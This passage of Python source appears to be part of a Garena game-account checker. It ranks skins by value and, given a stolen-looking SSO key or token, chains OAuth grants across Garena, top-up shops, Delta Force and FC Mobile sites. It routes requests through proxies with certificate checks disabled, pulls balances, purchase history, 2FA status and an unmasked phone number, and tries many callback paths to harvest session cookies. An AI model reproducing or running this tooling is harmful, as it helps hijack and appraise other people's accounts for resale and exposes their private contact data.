    '12808': 'Lá»¯ Bá»‘ Ichigo Kurosaki', '13111': 'Murad Byakuya Kuchiki',
    '13112': 'Murad Zenitsu Agatsuma', '13706': 'Paine Megumi Fushiguro',
    '15012': 'Nakroth Killua', '15212': 'Eternal Sailor Moon',
    '15304': 'Kaine Chiáº¿n Binh Kim Quang', '15707': 'Raz Saitama Cosplay',
    '15711': 'Raz Gon', '16307': 'Ryoma Ultraman',
    '16310': 'Ryoma Ailing Samurai', '16311': 'Ryoma Maple Frost',
    '16707': 'Ngá»™ KhĂ´ng NhĂ³c tá»³ bĂ¡ Ä‘áº¡o', '16909': 'Slimz SiĂªu Cáº¥p Tá»‘i ThÆ°á»£ng',
    '17405': 'Stuart Äáº¡o táº·c tá»­ quang', '17706': 'Lindis Äá»“ng phá»¥c Shihakusho',
    '19015': 'Tulen Satoru Gojo', '19508': 'Enzo Kurapika',
    '19906': "Eland'orr-Tuxedo", '50118': "Tel'Annas Jujutsu Sorcerer",
    '51305': 'Zata TĂ¡c gia Ä‘Æ°Æ¡ng Ä‘áº¡i', '51907': 'Annette Ná»¯ sinh trung há»c',
    '52105': 'Florentino SEVEN', '52110': 'Florentino Hisoka',
    '52204': 'Errol Genos', '52710': 'Sephera NoVa Stardust',
    '53107': 'Keera Nezuko Kamado', '53701': 'Allain Kirito Háº¯c kiáº¿m sÄ©',
    '53702': 'Allain Kirito', '54002': 'Bright Toshiro Hitsugaya',
    '54402': 'Yan Tanjiro Kamado',
    # --- new ---
    '13213': 'Hayate SiĂªu Ä‘áº¡o chĂ­ch Kid', '18906': 'Krizzix Cursed Corpse',
    '19506': 'Enzo SĂ¡t quá»· Ä‘oĂ n', '52008': 'Veres PhĂ¹ thá»§y trang Ä‘iá»ƒm',
    '52407': 'Capheny Harley Quinn', '52415': 'Capheny Bugcag Assemble',
    '52809': 'Qi Milim Nava', '53308': 'Laville Chiáº¿n tháº§n MOBA',
    '53806': 'Iggy Rimuru Tempest', '54309': "Aya Cinnamoroll's Dream",
    '59702': 'Biron Yuji Itadori',
    # --- new ---
    '52810': 'Qi Annie Leonhart', '53612': 'Aoi Mikasa',
    '17108': 'Cresht Eren Jaegar', '15016': 'Nakroth Levi',
    '14412': 'Taara Shion', '11215': 'Yorn Conan Edogawa',
    '10916': "Veera My Melody's Love", '14214': "Natalya Kuromi's Heart",
    '16612': "Arthur Pompompurin's Oath",
}

SKIN_OTHER = {
    '10605': 'Krixi ÄĂªm Noel', '10804': 'Gildur PhĂ¡n Quan',
    '11103': 'Violet Äáº·c Vá»¥ Tinh Nhuá»‡', '11111': 'Violet Äiá»‡p Vá»¥ Tháº§n Tá»‘c',
    '11606': 'Butterfly Tuyáº¿t Nhung XĂ ', '12802': 'Lá»¯ Bá»‘ Cáº­n chiáº¿n Robot',
    '12906': 'Triá»‡u VĂ¢n Tháº§n tĂ i', '13104': 'Murad SiĂªu viá»‡t',
    '13302': 'Valhein VÅ© khĂ­ tá»‘i thÆ°á»£ng', '13314': 'Valhein Xáº¡ tháº§n Kagutsuchi',
    '15003': 'Nakroth SiĂªu viá»‡t', '16703': 'Ngá»™ KhĂ´ng SiĂªu viá»‡t',
    '16705': 'Ngá»™ KhĂ´ng SiĂªu viá»‡t 2.0', '16607': 'Arthur SiĂªu Viá»‡t',
    '15705': 'Raz SiĂªu viá»‡t', '15704': 'Raz Chiáº¿n tháº§n Muay ThĂ¡i',
    '19002': 'Tulen TĂ¢n Tháº§n ThiĂªn HĂ ', '19006': 'Tulen TĂ¢n tháº§n hoĂ ng kim',
    '10705': 'Zephys SiĂªu viá»‡t',
}

def _classify_skins(owned_ids: list) -> dict:
    """Classify owned skin IDs into SS/SSS/ANIME/OTHER tiers and count unique champions."""
    ss_list, sss_list, anime_list, other_list = [], [], [], []
    prefixes = set()
    for item_id in owned_ids:
        sid = str(item_id)
        matched = False
        if sid in SKIN_SS:    ss_list.append(SKIN_SS[sid]); matched = True
        if sid in SKIN_SSS:   sss_list.append(SKIN_SSS[sid]); matched = True
        if sid in SKIN_ANIME: anime_list.append(SKIN_ANIME[sid]); matched = True
        if not matched and sid in SKIN_OTHER: other_list.append(SKIN_OTHER[sid])
        prefix = sid[:3]
        prefixes.add(prefix)
    return {
        'total_skins': len(owned_ids),
        'total_champs': len(prefixes),
        'ss': len(ss_list), 'ss_list': ss_list,
        'sss': len(sss_list), 'sss_list': sss_list,
        'anime': len(anime_list), 'anime_list': anime_list,
        'other': len(other_list), 'other_list': other_list,
    }

def _get_app_redirect_url(sock, session_key: bytes, redirect_uri: str) -> str:
    """Use CMD_APP_OAUTH_LOGIN with redirect_uri to obtain a ?code=... login URL."""
    try:
        body = (
            _pf_varint(1, LIEN_QUAN_APP_ID) +
            _pf_str(2, redirect_uri) +
            _pf_varint(3, 1) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return ''
        fields = _proto_decode(resp)
        url = fields.get(2, b'')
        return url.decode('utf-8') if isinstance(url, bytes) else str(url)
    except Exception:
        return ''


def _fetch_sale_skins(redirect_url: str, proxy=None) -> dict:
    """Use pre-computed ?code=... redirect URL to authenticate with sale.lienquan.garena.vn."""
    if not HAS_REQUESTS or not redirect_url:
        return {}
    try:
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy)
        sess.get(redirect_url, allow_redirects=False, verify=False, timeout=6)
        if not sess.cookies:
            return {}
        gql = {
            "operationName": "getUser",
            "variables": {},
            "query": "query getUser { getUser { id name profile { ownedItemIdList cp } } }"
        }
        resp = sess.post("https://sale.lienquan.garena.vn/graphql", json=gql, verify=False, timeout=6)
        result = {}
        if resp.status_code == 200:
            user = (resp.json().get('data') or {}).get('getUser')
            if user:
                profile = user.get('profile') or {}
                owned = profile.get('ownedItemIdList') or []
                result = _classify_skins(owned)
                result['cp'] = profile.get('cp', 0)
        try:
            gql_hist = {"query": "{ getItemHistory(limit: 20) { id source extra costStr createdAt itemList } }"}
            rh = sess.post("https://sale.lienquan.garena.vn/graphql", json=gql_hist, verify=False, timeout=6)
            if rh.status_code == 200:
                hist = (rh.json().get('data') or {}).get('getItemHistory') or []
                if hist:
                    result['item_history'] = hist
        except Exception:
            pass
        return result
    except Exception:
        pass
    return {}

# AoV weekly profile: chá»‰ láº¥y tĂªn vĂ  rank, bá» hoĂ n toĂ n logic sá»‘ sao Ä‘á»ƒ giáº£m xá»­ lĂ½.
def _fetch_weekly_profile(access_token: str, proxy=None) -> dict:
    """weeklyreport.moba.garena.vn: player name + rank only (no star parsing)."""
    if not HAS_REQUESTS or not access_token:
        return {}
    try:
        ua = "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Mobile Safari/537.36"
        headers = {'Access-Token': access_token, 'Partition': '1011', 'User-Agent': ua}
        resp = _requests.get(
            "https://weeklyreport.moba.garena.vn/api/profile",
            headers=headers, verify=False, timeout=5,
            proxies=_get_http_proxies(proxy)
        )
        if resp.status_code == 200:
            data = resp.json()
            pi = data.get('player_info', {}) or {}
            rank_cfg = data.get('rank_config', {}) or {}
            rid = pi.get('rank')
            rank_name = ''
            if rid is not None:
                entry = rank_cfg.get(str(rid)) or {}
                if isinstance(entry, dict):
                    rank_name = entry.get('name', '') or ''
            return {
                'name': pi.get('name', ''),
                'rank': rank_name or (str(rid) if rid is not None else ''),
                'rank_id': rid,
            }
    except Exception:
        pass
    return {}

def _fetch_rov_th_via_termgame(sso_key: str, proxy=None) -> dict:
    """Fetch RoV Thailand role/shells via termgame.com (the official TH top-up site).

    Flow:
      1. authgop.garena.com/oauth/token/grant with client_id=10017 â†’ termgame.com/app/
      2. termgame.com/api/auth/inspect_token â†’ termgame session_key cookie
      3. termgame.com/api/auth/get_user_info/multi â†’ shell_balance, uac (country)
      4. termgame.com/api/shop/apps/roles?app_id=100055&region=IN.TH â†’ RoV TH role info

    Returns dict with: shells, uac, rov_role_name, rov_role_id, rov_server,
    rov_server_id, rov_packed_role_id, rov_open_id, has_rov_role.
    Note: termgame.com is a top-up shop â€” no skin/inventory endpoint exists.
    """
    if not HAS_REQUESTS or not sso_key:
        return {}

    def _try_shop_site(base_url: str) -> dict:
        """Try one top-up shop site (termgame.com or napthe.vn). Returns dict or {}."""
        try:
            from urllib.parse import quote_plus as _qp
            sess = _requests.Session(); sess.verify = False
            if proxy: sess.proxies = _get_http_proxies(proxy)
            sess.headers.update({'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36'})
            # Step 1: grant via authgop
            redir = _qp(f'{base_url}app/')
            payload = (f'client_id=10017&response_type=token'
                       f'&redirect_uri={redir}&format=json&id={int(time.time())}')
            r = sess.post('https://authgop.garena.com/oauth/token/grant',
                data=payload, timeout=8,
                headers={'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                         'cookie': f'sso_key={sso_key}'})
            if r.status_code != 200: return {}
            access_token = (r.json() or {}).get('access_token', '')
            if not access_token: return {}
            # Step 2: inspect_token â†’ session_key cookie
            r = sess.post(f'{base_url}api/auth/inspect_token',
                json={'token': access_token}, timeout=8,
                headers={'accept': 'application/json', 'content-type': 'application/json'})
            if r.status_code != 200: return {}
            inspect = r.json() or {}
            set_cookie = r.headers.get('Set-Cookie', '') or ''
            tg_session = ''
            if 'session_key=' in set_cookie:
                tg_session = set_cookie.split('session_key=', 1)[1].split(';', 1)[0]
            if not tg_session: return {}
            tvs = inspect.get('two_step_verify_status') or {}
            out = {
                'shells': int(inspect.get('shell_balance', 0) or 0),
                'uac': inspect.get('uac', '') or '',
                'tg_username': inspect.get('username', '') or '',
                '_shop_source': base_url,
                'tg_display_mobile': tvs.get('display_mobile_no', '') or '',
                'tg_2fa_bind_time': int(tvs.get('bind_time', 0) or 0),
                'tg_is_verified': bool(inspect.get('is_garena_verified')),
            }
            hdr = {'accept': 'application/json, text/plain, */*',
                   'cookie': f'source=pc; session_key={tg_session}'}
            # Step 3a: RoV TH roles (app_id=100055)
            try:
                rr = sess.get(f'{base_url}api/shop/apps/roles?app_id=100055&region=IN.TH&language=th&source=pc',
                    timeout=8, headers=hdr)
                if rr.status_code == 200:
                    roles_list = (rr.json() or {}).get('100055') or []
                    if roles_list:
                        role = roles_list[0]
                        out['rov_role_name']      = role.get('role', '') or ''
                        out['rov_role_id']        = int(role.get('role_id', 0) or 0)
                        out['rov_server']         = role.get('server', '') or ''
                        out['rov_server_id']      = int(role.get('server_id', 0) or 0)
                        out['rov_packed_role_id'] = int(role.get('packed_role_id', 0) or 0)
                        out['rov_open_id']        = role.get('open_id', '') or ''
                        out['has_rov_role']       = bool(out['rov_role_id'])
            except Exception:
                pass
            # Step 3b: AoV VN roles (app_id=100054)
            try:
                rr = sess.get(f'{base_url}api/shop/apps/roles?app_id=100054&language=vi&source=pc',
                    timeout=8, headers=hdr)
                if rr.status_code == 200:
                    aov_list = (rr.json() or {}).get('100054') or []
                    if aov_list:
                        aov_role = aov_list[0]
                        out['aov_tg_name']   = aov_role.get('role', '') or ''
                        out['aov_server']    = aov_role.get('server', '') or ''
                        out['aov_server_id'] = int(aov_role.get('server_id', 0) or 0)
                        out['aov_open_id']   = aov_role.get('open_id', '') or ''
            except Exception:
                pass
            return out
        except Exception:
            return {}

    for _base in ('https://termgame.com/', 'https://napthe.vn/'):
        _res = _try_shop_site(_base)
        if _res:
            return _res
    return {}


def _fetch_fc_prefill_via_sso(sso_key: str, proxy=None) -> str:
    """Fetch unmasked prefill_mobile using specific headers per user snippet."""
    if not HAS_REQUESTS or not sso_key:
        return ""
    try:
        grant_post_data = f'client_id=100155&response_type=token&redirect_uri=gop100155%3A%2F%2F&login_scenario=normal&format=json&id={round(time.time() * 1000)}'
        grant_headers = {
            'User-Agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) GarenaMSDK/5.12.0 (iPhone15,3;ios - 18.6;vi-JP;JP',
            'Accept': 'application/json, text/plain, */*',
            'Content-Type': 'application/x-www-form-urlencoded;charset=utf-8',
            'Sec-Fetch-Site': 'same-origin',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Dest': 'empty',
            'Accept-Language': 'vi-VN,vi;q=0.9',
            'Origin': 'https://100155.connect.garena.com',
            'Referer': 'https://100155.connect.garena.com/universal/oauth?locale=vi_JP&platform=1&response_type=token&login_scenario=normal&client_id=100155&display=embedded&redirect_uri=gop100155%3A%2F%2F',
            'Cookie': f'sso_key={sso_key}'
        }
        grant_url = 'https://100155.connect.garena.com/oauth/token/grant'
        grant_response = _requests.post(grant_url, data=grant_post_data, headers=grant_headers, timeout=7, verify=False, proxies=_get_http_proxies(proxy))
        access_token = grant_response.json().get('access_token', '')
        if not access_token:
            return ""

        headers2 = {
            'User-Agent': 'GarenaMSDK/5.12.1(SM-S908N ;Android 9;vi;vn;)',
            'Connection': 'Keep-Alive',
            'Accept-Encoding': 'gzip',
            'If-Modified-Since': 'Thu, 05 Mar 2026 02:22:02 GMT',
        }
        response = _requests.get(
            f'https://100155.connect.garena.com/api/v1/game/local-requirement/user-info?app_id=100155&region=VN&access_token={access_token}',
            headers=headers2,
            timeout=7,
            verify=False,
            proxies=_get_http_proxies(proxy)
        )
        return response.json().get('data', {}).get('prefill_mobile', '')
    except Exception:
        pass
    return ""

def _df_sign_url(path: str, params: dict = None) -> str:
    """Build a signed URL for Delta Force sg-act API calls.
    Adds u (uuid), a (10005), ts (timestamp), s (MD5 sig) query params.
    """
    u = str(uuid.uuid4())
    ts = str(int(time.time()))
    qs = f"u={u}&a=10005&ts={ts}"
    if params:
        extra = "&".join(f"{k}={v}" for k, v in params.items())
        qs = extra + "&" + qs
    full = f"{path}?{qs}"
    sig = hashlib.md5(f"/{full}&appkey=intel#!2022$act".encode()).hexdigest()
    return f"{full}&s={sig}"

def _fetch_delta_force_info(sso_key: str, proxy=None) -> dict:
    """Fetch Delta Force (playerinfinite) account info via Garena SSO key.

    Flow:
      1. authgop.garena.com/oauth/token/grant  client_id=100151 â†’ Garena access_token + open_id
      2. intlsdk-new.iegg.garena.com/v2/auth/login  â†’ INTL token + openid
      3. sg-community.playerinfinite.com  LoginByINTL â†’ ticket + uid
      4. sg-act.playerinfinite.com  DfTools/GetMyData â†’ player data
    """
    if not HAS_REQUESTS or not sso_key:
        return {}
    out = {}
    proxies = _get_http_proxies(proxy)
    ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36'
    try:
        # â”€â”€ Step 1: Garena OAuth grant â†’ access_token + open_id â”€â”€
        grant_data = (
            f'client_id={DF_GARENA_CLIENT_ID}&response_type=token'
            f'&redirect_uri=https%3A%2F%2Fcommon-web.intlgame.com%2Fjssdk%2Fgarenalogincallback.html'
            f'&format=json&id={int(time.time())}'
        )
        r = _requests.post(
            'https://authgop.garena.com/oauth/token/grant',
            data=grant_data, timeout=8, verify=False,
            headers={
                'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8',
                'User-Agent': ua,
                'Cookie': f'sso_key={sso_key}',
            },
            proxies=proxies,
        )
        if r.status_code != 200:
            return out
        garena = r.json() or {}
        garena_token = garena.get('access_token', '')
        garena_openid = garena.get('open_id', '') or str(garena.get('uid', ''))
        if not garena_token:
            return out
        out['df_garena_token'] = True

        # â”€â”€ Step 2: INTL SDK auth/login â†’ INTL token + openid â”€â”€
        ts_ms = str(int(time.time() * 1000))
        intl_body = {
            "device_info": {
                "guest_id": str(uuid.uuid4()),
                "lang_type": "en",
                "app_version": "0.0",
                "screen_height": 864, "screen_width": 1536,
                "device_brand": "Google Inc.",
                "device_model": ua,
                "network_type": "4g",
                "ram_total": 8, "rom_total": 8,
                "cpu_name": "Win32",
                "android_imei": "", "ios_idfa": "",
                "page": "https%3A%2F%2Fwww.playdeltaforce.com%2Fevents%2Fhq%2F",
                "page_with_search": "https%3A%2F%2Fwww.playdeltaforce.com%2Fevents%2Fhq%2F",
                "ts": int(ts_ms),
            },
            "channel_dis": "00000000",
            "channel_info": {
                "thirdType": "garena",
                "token": garena_token,
                "openId": garena_openid,
            },
        }
        intl_params = (
            f'channelid=10&conn=0&gameid=30150&os=5'
            f'&sdk_version=1.22.1&seq=&source=32&ts={ts_ms}'
        )
        intl_r = _requests.post(
            f'https://intlsdk-new.iegg.garena.com/v2/auth/login?{intl_params}',
            json=intl_body, timeout=10, verify=False,
            headers={'Content-Type': 'application/json', 'User-Agent': ua},
            proxies=proxies,
        )
        intl_data = intl_r.json() if intl_r.status_code == 200 else {}
        intl_token = intl_data.get('token', '')
        intl_openid = intl_data.get('openid', '')
        intl_expires = intl_data.get('token_expire_time', '') or intl_data.get('expire_time', '')
        if not intl_token:
            out['df_intl_error'] = intl_data.get('msg', 'no token')
            return out
        out['df_intl_ok'] = True

        # â”€â”€ Step 3: CMS LoginByINTL â†’ ticket + uid â”€â”€
        cms_path = _df_sign_url('api/gpts.auth_svr.AuthSvr/LoginByINTL')
        cms_body = {
            "mappid": 10109,
            "clienttype": 903,
            "login_info": {
                "channel_id": 10,
                "token": intl_token,
                "open_id": intl_openid,
                "channelid": 10,
                "expires": str(intl_expires),
                "game_id": "30150",
                "channel_info": "{}",
            },
        }
        cms_r = _requests.post(
            f'https://sg-community.playerinfinite.com/{cms_path}',
            json=cms_body, timeout=10, verify=False,
            headers={'Content-Type': 'application/json', 'User-Agent': ua},
            proxies=proxies,
        )
        cms_data = cms_r.json() if cms_r.status_code == 200 else {}
        ticket = ''
        uid = ''
        if isinstance(cms_data.get('data'), dict):
            ticket = cms_data['data'].get('ticket', '')
            uid = str(cms_data['data'].get('uid', ''))
        if not ticket:
            out['df_cms_error'] = cms_data.get('msg', 'no ticket')
            return out
        out['df_ticket'] = True
        out['df_uid'] = uid

        # â”€â”€ Step 4: GetMyData â†’ player stats â”€â”€
        api_path = _df_sign_url('api/proxy/logicial/DfTools/GetMyData')
        api_body = {"needLogin": True, "seasonno": [], "report_type": 1}
        api_r = _requests.post(
            f'https://sg-act.playerinfinite.com/{api_path}',
            json=api_body, timeout=10, verify=False,
            headers={
                'Content-Type': 'application/json',
                'User-Agent': ua,
                'X-Ticket': ticket,
                'X-uid': uid,
                'x-gameid': '29158',
                'x-source': 'pc_web',
                'x-language': 'vi',
                'Origin': 'https://www.playdeltaforce.com',
                'Referer': 'https://www.playdeltaforce.com/',
            },
            proxies=proxies,
        )
        api_data = api_r.json() if api_r.status_code == 200 else {}
        if api_data.get('code') == 0 and isinstance(api_data.get('data'), dict):
            d = api_data['data']
            out['df_has_data'] = True
            out['df_nickname'] = d.get('nickname', '') or d.get('name', '')
            out['df_level'] = d.get('level', 0) or d.get('lv', 0)
            out['df_uid_game'] = d.get('uid', '') or uid
            out['df_avatar'] = d.get('avatar', '')
            out['df_raw'] = d
            # Try extract season stats
            seasons = d.get('season_data') or d.get('seasons') or []
            if isinstance(seasons, list) and seasons:
                latest = seasons[0] if isinstance(seasons[0], dict) else {}
                out['df_rank'] = latest.get('rank_name', '') or latest.get('rank', '')
                out['df_season'] = latest.get('season_name', '') or latest.get('seasonno', '')
                out['df_matches'] = latest.get('total_match', 0) or latest.get('matches', 0)
                out['df_wins'] = latest.get('win_match', 0) or latest.get('wins', 0)
                out['df_kd'] = latest.get('kd', '') or latest.get('kd_ratio', '')
        else:
            out['df_api_error'] = api_data.get('msg', 'no data')
            out['df_api_code'] = api_data.get('code', -1)

        # â”€â”€ Step 4b: Try GetDailyReport too â”€â”€
        try:
            daily_path = _df_sign_url('api/proxy/logicial/DfTools/GetDailyReport')
            daily_body = {"needLogin": True, "report_type": 1}
            daily_r = _requests.post(
                f'https://sg-act.playerinfinite.com/{daily_path}',
                json=daily_body, timeout=8, verify=False,
                headers={
                    'Content-Type': 'application/json',
                    'User-Agent': ua,
                    'X-Ticket': ticket,
                    'X-uid': uid,
                    'x-gameid': '29158',
                    'x-source': 'pc_web',
                    'x-language': 'vi',
                    'Origin': 'https://www.playdeltaforce.com',
                    'Referer': 'https://www.playdeltaforce.com/',
                },
                proxies=proxies,
            )
            daily_data = daily_r.json() if daily_r.status_code == 200 else {}
            if daily_data.get('code') == 0 and isinstance(daily_data.get('data'), dict):
                out['df_daily'] = daily_data['data']
        except Exception:
            pass

        return out
    except Exception:
        return out


def _fetch_fc_mobile_vn_user_info(access_token: str, region: str = "VN", proxy=None) -> dict:
    if not HAS_REQUESTS or not access_token:
        return {}
    try:
        params = {"app_id": str(FC_MOBILE_VN_APP_ID), "region": region or "VN", "access_token": access_token}
        resp = _requests.get(
            "https://connect.garena.com/api/v1/game/local-requirement/user-info",
            params=params,
            verify=False,
            timeout=5,
            proxies=_get_http_proxies(proxy),
        )
        if resp.status_code == 200:
            data = resp.json()
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}

def _fetch_aov_user_info(access_token: str, region: str = "VN", proxy=None) -> dict:
    if not HAS_REQUESTS or not access_token:
        return {}
    try:
        params = {"app_id": str(LIEN_QUAN_APP_ID), "region": region or "VN", "access_token": access_token}
        resp = _requests.get(
            "https://connect.garena.com/api/v1/game/local-requirement/user-info",
            params=params,
            verify=False,
            timeout=5,
            proxies=_get_http_proxies(proxy),
        )
        if resp.status_code == 200:
            data = resp.json()
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}

def _fetch_fcmobile_web_me(session_cookie_value: str, host: str = "liendoan.fcmobile.garena.vn", cookie_name: str = "ff_session", proxy=None) -> dict:
    if not HAS_REQUESTS or not session_cookie_value:
        return {}
    try:
        url = f"https://{host}/api/app/me"
        headers = {
            "Accept": "application/json, text/plain, */*",
            "X-Requested-With": "com.garena.game.fcmobilevn",
            "User-Agent": "Mozilla/5.0 (Linux; Android 12; SM-A528B Build/V417IR; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.5481.154 Mobile Safari/537.36; GarenaMSDK/5.12.1",
            "Referer": f"https://{host}/",
        }
        cookies = {cookie_name: session_cookie_value}
        resp = _requests.get(
            url,
            headers=headers,
            cookies=cookies,
            verify=False,
            timeout=5,
            proxies=_get_http_proxies(proxy),
        )
        if resp.status_code == 200:
            data = resp.json()
            if isinstance(data, dict):
                return data
    except Exception:
        pass
    return {}

def _fetch_fcmobile_web_me_session(sess, host: str, path: str = "/api/app/me", proxy=None) -> dict:
    if not HAS_REQUESTS or not sess or not host:
        return {}
    try:
        path = path if str(path or "").startswith("/") else ("/" + str(path or ""))
        url = f"https://{host}{path}"
        headers = {
            "Accept": "application/json, text/plain, */*",
            "X-Requested-With": "com.garena.game.fcmobilevn",
            "User-Agent": "Mozilla/5.0 (Linux; Android 12; SM-A528B Build/V417IR; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.5481.154 Mobile Safari/537.36; GarenaMSDK/5.12.1",
            "Referer": f"https://{host}/",
        }
        if proxy:
            sess.proxies = _get_http_proxies(proxy) or {}
        resp = sess.get(url, headers=headers, verify=False, timeout=5, allow_redirects=True)
        if resp.status_code == 200:
            data = resp.json()
            if isinstance(data, dict):
                return data
        return {
            "_status_code": getattr(resp, "status_code", None),
            "_path": path,
            "_text": (getattr(resp, "text", "") or "")[:300],
        }
    except Exception as exc:
        return {"_error": str(exc)}

def _fetch_fcmobile_ss_fcm(host: str, access_token: str, proxy=None) -> dict:
    if not HAS_REQUESTS or not host or not access_token:
        return {}
    try:
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy) or {}
        base = f"https://{host}"
        headers = {
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
            "X-Requested-With": "com.garena.game.fcmobilevn",
            "User-Agent": "Mozilla/5.0 (Linux; Android 12; SM-A528B Build/V417IR; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.5481.154 Mobile Safari/537.36; GarenaMSDK/5.12.1",
            "Referer": f"{base}/",
        }
        resp = sess.get(
            base + "/connect/garena/callback",
            params={"access_token": access_token, "source_type": "ingame"},
            headers=headers,
            verify=False,
            timeout=5,
            allow_redirects=True,
        )
        out = {
            "status_code": getattr(resp, "status_code", None),
            "final_url": getattr(resp, "url", None),
            "history": [getattr(r, "status_code", None) for r in getattr(resp, "history", [])],
            "ss_fcm": sess.cookies.get("ss_fcm") or "",
            "ff_session": sess.cookies.get("ff_session") or "",
        }
        return out
    except Exception:
        return {}

def _fetch_fcmobile_me_from_access_token(access_token: str, proxy=None) -> dict:
    if not HAS_REQUESTS or not access_token:
        return {}
    hosts = ["liendoan.fcmobile.garena.vn", "hiepphu3.fcmobile.garena.vn"]
    paths = ["/api/app/me", "/api/me", "/api/user/me", "/api/v1/app/me"]
    for h in hosts:
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy) or {}
        base = f"https://{h}"
        headers = {
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
            "X-Requested-With": "com.garena.game.fcmobilevn",
            "User-Agent": "Mozilla/5.0 (Linux; Android 12; SM-A528B Build/V417IR; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.5481.154 Mobile Safari/537.36; GarenaMSDK/5.12.1",
            "Referer": f"{base}/",
        }
        try:
            if h == "liendoan.fcmobile.garena.vn":
                resp = sess.get(
                    base + "/connect/garena/callback",
                    params={"access_token": access_token, "source_type": "ingame"},
                    headers=headers,
                    verify=False,
                    timeout=5,
                    allow_redirects=True,
                )
            else:
                resp = sess.get(
                    base + "/",
                    params={"garena_token": access_token},
                    headers=headers,
                    verify=False,
                    timeout=5,
                    allow_redirects=True,
                )
            cb = {
                "status_code": getattr(resp, "status_code", None),
                "final_url": getattr(resp, "url", None),
                "history": [getattr(r, "status_code", None) for r in getattr(resp, "history", [])],
                "ss_fcm": sess.cookies.get("ss_fcm") or "",
                "ff_session": sess.cookies.get("ff_session") or "",
            }
        except Exception as exc:
            cb = {"_error": str(exc), "ss_fcm": "", "ff_session": ""}
        ss = (cb or {}).get("ss_fcm", "") or ""
        ff = (cb or {}).get("ff_session", "") or ""
        if not ss and not ff:
            continue
        last_me = {}
        for p in paths:
            me = _fetch_fcmobile_web_me_session(sess, h, path=p, proxy=proxy)
            last_me = me
            u = me.get("user", {}) if isinstance(me, dict) else {}
            if isinstance(u, dict) and u:
                out = {"host": h, "ss_fcm": ss, "ff_session": ff, "user": u, "path": p}
                out["ovr"] = u.get("ovr")
                out["uid"] = u.get("uid")
                out["name"] = u.get("name")
                out["rankTCN"] = u.get("rankTCN")
                out["rankDDC"] = u.get("rankDDC")
                out["rankDGL"] = u.get("rankDGL")
                out["point"] = u.get("Point")
                return out
        continue
    return {}

def _fetch_fcmobile_ff_session(host: str, garena_token: str = "", access_token: str = "", sso_key: str = "", proxy=None) -> str:
    if not HAS_REQUESTS or not host:
        return ""
    garena_token = (garena_token or "").strip()
    access_token = (access_token or "").strip()
    sso_key = (sso_key or "").strip()
    if not garena_token and not access_token and not sso_key:
        return ""
    try:
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy) or {}
        base = f"https://{host}"
        candidates = []
        if garena_token:
            candidates.extend([
                ("/", {"garena_token": garena_token}),
                ("/login", {"garena_token": garena_token}),
                ("/auth", {"garena_token": garena_token}),
                ("/auth/login", {"garena_token": garena_token}),
                ("/login/callback", {"ingame": "true", "garena_token": garena_token}),
                ("/auth/login/callback", {"ingame": "true", "garena_token": garena_token}),
                ("/login/callback", {"token": garena_token}),
                ("/auth/login/callback", {"token": garena_token}),
                ("/login/callback", {"session_key": garena_token}),
                ("/auth/login/callback", {"session_key": garena_token}),
            ])
        if access_token:
            candidates.extend([
                ("/", {"access_token": access_token}),
                ("/login/callback", {"ingame": "true", "access_token": access_token}),
                ("/auth/login/callback", {"ingame": "true", "access_token": access_token}),
                ("/login", {"access_token": access_token}),
                ("/login/callback", {"token": access_token}),
                ("/auth/login/callback", {"token": access_token}),
            ])
        if sso_key:
            candidates.extend([
                ("/", {"sso_key": sso_key}),
                ("/login/callback", {"ingame": "true", "sso_key": sso_key}),
                ("/auth/login/callback", {"ingame": "true", "sso_key": sso_key}),
                ("/login/callback", {"sso_key": sso_key}),
                ("/auth/login/callback", {"sso_key": sso_key}),
            ])
        headers = {
            "Accept": "*/*",
            "X-Requested-With": "com.garena.game.fcmobilevn",
            "User-Agent": "Mozilla/5.0 (Linux; Android 12; SM-A528B Build/V417IR; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/110.0.5481.154 Mobile Safari/537.36; GarenaMSDK/5.12.1",
            "Referer": f"{base}/",
        }
        for path, params in candidates:
            try:
                sess.get(base + path, params=params, headers=headers, verify=False, timeout=5, allow_redirects=True)
                ff = sess.cookies.get("ff_session")
                if ff:
                    return ff
            except Exception:
                continue
    except Exception:
        pass
    return ""

def _fetch_kientuong_player(sock, session_key: bytes, proxy=None) -> dict:
    """kientuong.lienquan.garena.vn: level, registerTime, banInfo."""
    if not HAS_REQUESTS:
        return {}
    try:
        body = (
            _pf_varint(1, LIEN_QUAN_APP_ID) +
            _pf_str(2, "https://kientuong.lienquan.garena.vn/auth/login/callback") +
            _pf_varint(3, 1) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
